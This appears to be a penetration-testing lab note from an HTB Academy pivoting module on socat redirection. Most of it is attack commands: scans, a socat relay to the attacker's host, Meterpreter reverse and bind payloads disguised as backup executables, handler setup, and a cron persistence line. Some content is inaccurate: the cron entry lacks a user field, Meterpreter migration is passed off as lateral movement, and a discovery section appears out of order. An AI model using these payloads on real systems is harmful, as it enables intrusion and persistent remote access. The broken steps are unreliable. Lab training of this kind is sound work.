```markdown
---
tags:
  - cpts
  - penetration-testing
  - socat
date: "2023-10-05"
status: complete
difficulty: intermediate
---

# Socat Redirection with a Reverse Shell

> **🎯 Objective:** Understand and implement Socat redirection for pivoting in penetration testing.

---

## 📋 Overview

Socat is a bidirectional relay tool that can create pipe sockets between two independent network channels without needing to use SSH tunneling. It acts as a redirector that can listen on one host and port and forward that data to another IP address and port, making it an excellent tool for pivoting and traffic redirection scenarios.

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sS -p- 10.129.202.64
```

### Service-Specific Enumeration
```bash
nmap --script http-methods,http-title -p80 10.129.202.64
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Insecure HTTP services on pivot host | Information disclosure, potential misconfiguration | Medium |
| Open ports without proper firewall rules | Exposure to unauthorized access | High |

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Socat Redirection with Reverse Shell
```bash
# On Ubuntu pivot host (172.16.5.129)
socat TCP4-LISTEN:8080,fork TCP4:10.10.14.18:80

# Create Windows HTTPS Meterpreter payload
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=172.16.5.129 -f exe -o backupscript.exe LPORT=8080

# Configure Metasploit handler
sudo msfconsole
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_https
set lhost 0.0.0.0
set lport 80
run
```

### Attack Vector 2: Socat Bind Shell Redirection
```bash
# On Ubuntu pivot host (172.16.5.129)
socat TCP4-LISTEN:8080,fork TCP4:172.16.5.19:8443

# Generate bind TCP Meterpreter payload
msfvenom -p windows/x64/meterpreter/bind_tcp -f exe -o backupjob.exe LPORT=8443

# Configure Metasploit handler
sudo msfconsole
use exploit/multi/handler
set payload windows/x64/meterpreter/bind_tcp
set RHOST 10.129.202.64
set LPORT 8080
run
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Check for writable directories and files
find / -writable -type d 2>/dev/null
find / -user root -perm -200 -type f 2>/dev/null

# Exploit misconfigurations or vulnerabilities
```

### Persistence & Lateral Movement
```bash
# Create a cron job for persistence
echo "*/5 * * * * /usr/bin/socat TCP4-LISTEN:8080,fork TCP4:172.16.5.19:8443" > /etc/cron.d/pivot_socat

# Use Meterpreter to move laterally
meterpreter > migrate <PID>
```

---

## 🔍 Phase 1: Discovery & Enumeration (Continued)

### Service-Specific Enumeration (Bind Shell)
```bash
nmap --script http-methods,http-title -p8443 172.16.5.19
```

---

## 🧮 Bind vs Reverse Shell Decision Matrix

| Criteria | Use Bind Shells When | Use Reverse Shells When |
|---|---|---|
| Firewall blocks outbound connections | ✅ | ❌ |
| Multiple sessions needed to same target | ✅ | ❌ |
| Persistent access required despite payload restarts | ✅ | ❌ |
| Network architecture favors inbound connections | ✅ | ❌ |
| Firewall blocks inbound connections (most common) | ❌ | ✅ |
| NAT/Proxy environments present | ❌ | ✅ |
| Stealth is priority (outbound less suspicious) | ❌ | ✅ |

---

## 📚 References

- **HTB Academy**: Pivoting, Tunneling & Port Forwarding - Pages 6 & 7
- **Socat Manual**: [Official Documentation](http://www.dest-unreach.org/socat/doc/socat.html)
- **SANS**: [Socat for Port Forwarding](https://www.sans.org/blog/socat-redirection/)
- **Penetration Testing**: [Socat Cheat Sheet](https://highon.coffee/blog/socat-cheat-sheet/)
- **Red Team Notes**: [Socat Pivoting Techniques](https://ired.team/offensive-security/lateral-movement/socat-redirection)
```